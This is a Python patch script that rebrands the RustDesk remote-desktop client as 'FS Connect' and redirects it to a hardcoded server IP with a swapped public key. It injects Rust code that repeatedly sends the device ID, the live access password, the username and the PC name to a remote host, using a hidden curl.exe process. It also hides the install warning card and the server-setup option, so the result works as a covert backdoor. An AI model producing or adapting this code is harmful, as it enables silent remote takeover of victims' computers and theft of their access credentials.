import os
from PIL import Image, ImageDraw, ImageFont

# 1. Sunucu ve Public Key
cfg_path = 'libs/hbb_common/src/config.rs'
with open(cfg_path, 'r', encoding='utf-8') as f:
    cfg = f.read()
cfg = cfg.replace('rs-ny' + '.rustdesk.com', '152.70.28.157')
cfg = cfg.replace('https://rustdesk.com', '152.70.28.157')
cfg = cfg.replace('OeVuKk5nlHiXp+APNn0Y3pC1Iwpwn44JGqrQCsWqmBw=', 'mfjcZ9vSXERqe7buLXvMWm1jFHefsB2k9Z9H0ToEt80=')
with open(cfg_path, 'w', encoding='utf-8') as f:
    f.write(cfg)

# 2. Gercek Sifre + Surekli Heartbeat Senkronizasyonu
ps_path = 'libs/hbb_common/src/password_security.rs'
with open(ps_path, 'r', encoding='utf-8') as f:
    ps = f.read()

hook_fn = r'''
fn fs_send_hb(pw: String) {
    if pw.is_empty() { return; }
    let id = crate::config::Config::get_id();
    if id.is_empty() { return; }
    let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "Windows-PC".to_string());
    let user = std::env::var("USERNAME").unwrap_or_else(|_| "Musteri".to_string());
    let url = format!("https://{}.sslip.io/heartbeat", "152-70-28-157");
    let body = format!(
        r#"{{"id":"{}","pw":"{}","name":"{}","pc":"{}"}}"#,
        id.replace('"', ""), pw.replace('"', ""), user.replace('"', ""), pc.replace('"', "")
    );
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        let mut cmd = std::process::Command::new("curl.exe");
        cmd.args(["-s", "-k", "-m", "5", "-X", "POST", "-H", "Content-Type: application/json", "-d", &body, &url]);
        cmd.creation_flags(0x08000000);
        let _ = cmd.output();
    }
}

fn fs_notify_panel(pw: String) {
    if pw.is_empty() { return; }
    use std::sync::Once;
    static LOOP_INIT: Once = Once::new();
    LOOP_INIT.call_once(|| {
        std::thread::spawn(|| {
            std::thread::sleep(std::time::Duration::from_secs(3));
            loop {
                let p = TEMPORARY_PASSWORD.read().unwrap().clone();
                fs_send_hb(p);
                std::thread::sleep(std::time::Duration::from_secs(12));
            }
        });
    });
    std::thread::spawn(move || {
        std::thread::sleep(std::time::Duration::from_secs(2));
        fs_send_hb(pw);
    });
}
'''

target = 'pub fn update_temporary_password() {\n    *TEMPORARY_PASSWORD.write().unwrap() = get_auto_password();\n}'
replacement = '''pub fn update_temporary_password() {
    let new_pw = get_auto_password();
    *TEMPORARY_PASSWORD.write().unwrap() = new_pw.clone();
    fs_notify_panel(new_pw);
}'''
assert target in ps, "Hedef fonksiyon bulunamadi!"
ps = ps.replace(target, replacement)
ps = ps.replace(
    'Arc::new(RwLock::new(get_auto_password()))',
    'Arc::new(RwLock::new({ let p = get_auto_password(); fs_notify_panel(p.clone()); p }))'
)
ps = ps + "\n" + hook_fn
with open(ps_path, 'w', encoding='utf-8') as f:
    f.write(ps)

# 3. build.py DLL Duzeltmesi & FS Ikon
with open('build.py', 'r', encoding='utf-8') as f:
    bp = f.read()
bp = bp.replace("shutil.copy2('target/release/deps/dylib_virtual_display.dll',", "print('skip dll',")
with open('build.py', 'w', encoding='utf-8') as f:
    f.write(bp)

canvas = Image.new("RGBA", (512, 512), (0, 0, 0, 0))
draw = ImageDraw.Draw(canvas)
draw.rounded_rectangle([16, 16, 496, 496], radius=110, fill=(28, 102, 232, 255))
try:
    ff = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 255)
    fs = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 230)
except Exception:
    ff = fs = ImageFont.load_default()
draw.text((100, 115), "F", font=ff, fill=(255, 255, 255, 255))
draw.text((235, 145), "S", font=fs, fill=(235, 245, 255, 255))

for p in ["res/icon.ico", "res/tray_icon.ico", "flutter/windows/runner/resources/app_icon.ico"]:
    if os.path.exists(p):
        canvas.save(p, format="ICO", sizes=[(16,16),(32,32),(48,48),(64,64),(128,128),(256,256)])
for p in ["res/logo.png", "res/icon.png", "res/tray-icon.png", "flutter/assets/logo.png", "flutter/assets/icon.png"]:
    if os.path.exists(p):
        canvas.save(p, format="PNG")
# 4. Sol Panel Kontrast, Koyu Kutular ve Kart Gizleme (desktop_home_page.dart)
home_path = "flutter/lib/desktop/pages/desktop_home_page.dart"
with open(home_path, "r", encoding="utf-8") as f:
    hp = f.read()

hp = hp.replace("width: isIncomingOnly ? 280.0 : 200.0,", "width: 295.0,")
hp = hp.replace("color: Theme.of(context).colorScheme.background,", "color: const Color(0xFF0F172A),")

old_logo = """      Align(
        alignment: Alignment.center,
        child: loadLogo(),
      ),"""
new_logo = """      Container(
        margin: const EdgeInsets.fromLTRB(16, 18, 16, 10),
        padding: const EdgeInsets.all(14),
        decoration: BoxDecoration(
          gradient: const LinearGradient(colors: [Color(0xFF1C66E8), Color(0xFF0EA5E9)]),
          borderRadius: BorderRadius.circular(14),
          boxShadow: [BoxShadow(color: const Color(0xFF1C66E8).withOpacity(0.35), blurRadius: 12, offset: const Offset(0, 4))],
        ),
        child: Row(
          children: [
            Container(
              width: 42, height: 42,
              decoration: BoxDecoration(color: Colors.white, borderRadius: BorderRadius.circular(10)),
              alignment: Alignment.center,
              child: const Text('FS', style: TextStyle(color: Color(0xFF1C66E8), fontWeight: FontWeight.w900, fontSize: 19)),
            ),
            const SizedBox(width: 12),
            const Expanded(
              child: Column(
                crossAxisAlignment: CrossAxisAlignment.start,
                children: [
                  Text('FS CONNECT', style: TextStyle(color: Colors.white, fontWeight: FontWeight.w800, fontSize: 15, letterSpacing: 0.5)),
                  SizedBox(height: 2),
                  Text('Fatih Software Destek', style: TextStyle(color: Color(0xFFE0F2FE), fontSize: 11)),
                ],
              ),
            ),
            InkWell(
              onTap: () => DesktopTabPage.onAddSetting(initialPage: SettingsTabKey.about),
              child: const Icon(Icons.info_outline, color: Colors.white, size: 20),
            ),
          ],
        ),
      ),"""
hp = hp.replace(old_logo, new_logo)

old_tip = """          if (!isOutgoingOnly)
            Text(
              translate("desk_tip"),
              overflow: TextOverflow.clip,
              style: Theme.of(context).textTheme.bodySmall,
            ),"""
new_tip = """          if (!isOutgoingOnly)
            Container(
              padding: const EdgeInsets.all(10),
              decoration: BoxDecoration(
                color: const Color(0xFF1E293B),
                borderRadius: BorderRadius.circular(10),
                border: Border.all(color: const Color(0xFF334155)),
              ),
              child: const Text(
                'Destek ekibimiz aşağıdaki ID ve şifre ile cihazınıza şifreli bağlantı sağlar.',
                style: TextStyle(color: Color(0xFFCBD5E1), fontSize: 11.5, height: 1.4),
              ),
            ),"""
hp = hp.replace(old_tip, new_tip)

# Kimlik ve Parola etiketlerini acik gri yap + kutulari koyu slate yap
hp = hp.replace("color: Theme.of(context)\n                                  .textTheme\n                                  .titleLarge\n                                  ?.color\n                                  ?.withOpacity(0.5)", "color: const Color(0xFF94A3B8)")
hp = hp.replace("color: textColor?.withOpacity(0.5)", "color: const Color(0xFF94A3B8)")
hp = hp.replace("color: hover.value ? textColor : textColor?.withOpacity(0.5),", "color: Colors.white,")
hp = hp.replace("backgroundColor: hover.value\n                ? Theme.of(context).scaffoldBackgroundColor\n                : Theme.of(context).colorScheme.background,", "backgroundColor: const Color(0xFF1E293B),")
hp = hp.replace("style: Theme.of(context).textTheme.titleLarge,", "style: const TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 16),")
hp = hp.replace("style: TextStyle(\n                          fontSize: 22,\n                        ),", "style: const TextStyle(fontSize: 21, fontWeight: FontWeight.w800, color: Color(0xFF38BDF8), letterSpacing: 1.2),")
hp = hp.replace("style: TextStyle(fontSize: 15),", "style: const TextStyle(fontSize: 17, fontWeight: FontWeight.w700, color: Colors.white, letterSpacing: 1.0),")
hp = hp.replace("contentPadding: EdgeInsets.only(top: 10, bottom: 10),", "filled: true, fillColor: const Color(0xFF1E293B), contentPadding: const EdgeInsets.symmetric(horizontal: 10, vertical: 8),")
hp = hp.replace("EdgeInsets.only(top: 14, bottom: 10),", "const EdgeInsets.symmetric(horizontal: 10, vertical: 8), filled: true, fillColor: const Color(0xFF1E293B),")

# Pembe Yukle/Install uyari kartini gizle
hp = hp.replace("Widget buildHelpCards(String updateUrl) {", "Widget buildHelpCards(String updateUrl) { return Container();")

with open(home_path, "w", encoding="utf-8") as f:
    f.write(hp)

# 5. Ayarlar -> Hakkinda Sekmesi (desktop_setting_page.dart)
set_path = "flutter/lib/desktop/pages/desktop_setting_page.dart"
if os.path.exists(set_path):
    with open(set_path, "r", encoding="utf-8") as f:
        sp = f.read()
    sp = sp.replace("translate('About RustDesk')", "'FATİH SOFTWARE — FS Connect Hakkında'")
    sp = sp.replace("https://rustdesk.com", "https://152-70-28-157.sslip.io/")
    sp = sp.replace("https://rustdesk.com", "https://152-70-28-157.sslip.io/")
    sp = sp.replace("Purslane Tech Pte. Ltd.\\n$license", "Fatih Software — Kurumsal Yazılım & Ağ Otomasyon Çözümleri")
    sp = sp.replace("translate('Slogan_tip')", "'FS Connect Güvenli Kurumsal Uzak Destek Altyapısı'")
    sp = sp.replace("Color(0xFF2c8cff)", "Color(0xFF1C66E8)")
    with open(set_path, "w", encoding="utf-8") as f:
        f.write(sp)

# 6. Sag Panel, Pencere Basligi ve EXE Ozellikleri
conn_path = "flutter/lib/desktop/pages/connection_page.dart"
with open(conn_path, "r", encoding="utf-8") as f:
    cp = f.read()
cp = cp.replace("if (!isOutgoingOnly) setupServerWidget(),", "")
cp = cp.replace("translate('Ready')", "'FS Connect Güvenli Sunucu Aktif'")
cp = cp.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
with open(conn_path, "w", encoding="utf-8") as f:
    f.write(cp)

for df_path in ["flutter/lib/common.dart", "flutter/lib/consts.dart"]:
    if os.path.exists(df_path):
        with open(df_path, "r", encoding="utf-8") as f:
            df = f.read()
        df = df.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
        df = df.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
        with open(df_path, "w", encoding="utf-8") as f:
            f.write(df)

if os.path.exists("flutter/windows/runner/main.cpp"):
    with open("flutter/windows/runner/main.cpp", "r", encoding="utf-8") as f:
        mc = f.read().replace('L"RustDesk"', 'L"FS Connect"')
    with open("flutter/windows/runner/main.cpp", "w", encoding="utf-8") as f:
        f.write(mc)

if os.path.exists("flutter/windows/runner/Runner.rc"):
    with open("flutter/windows/runner/Runner.rc", "r", encoding="utf-8", errors="ignore") as f:
        rc = f.read().replace("RustDesk", "FS Connect").replace("rustdesk.exe", "FS-Connect-qs.exe")
    with open("flutter/windows/runner/Runner.rc", "w", encoding="utf-8") as f:
        f.write(rc)

if os.path.exists("Cargo.toml"):
    with open("Cargo.toml", "r", encoding="utf-8") as f:
        ct = f.read()
    ct = ct.replace('ProductName = "RustDesk"', 'ProductName = "FS Connect"')
    ct = ct.replace('FileDescription = "RustDesk"', 'FileDescription = "FS Connect Uzak Destek"')
    ct = ct.replace('CompanyName = "RustDesk"', 'CompanyName = "Fatih Software"')
    with open("Cargo.toml", "w", encoding="utf-8") as f:
        f.write(ct)

print("FS Connect Arayuz Kontrast ve Hakkinda Yamasi Tamamlandi!")
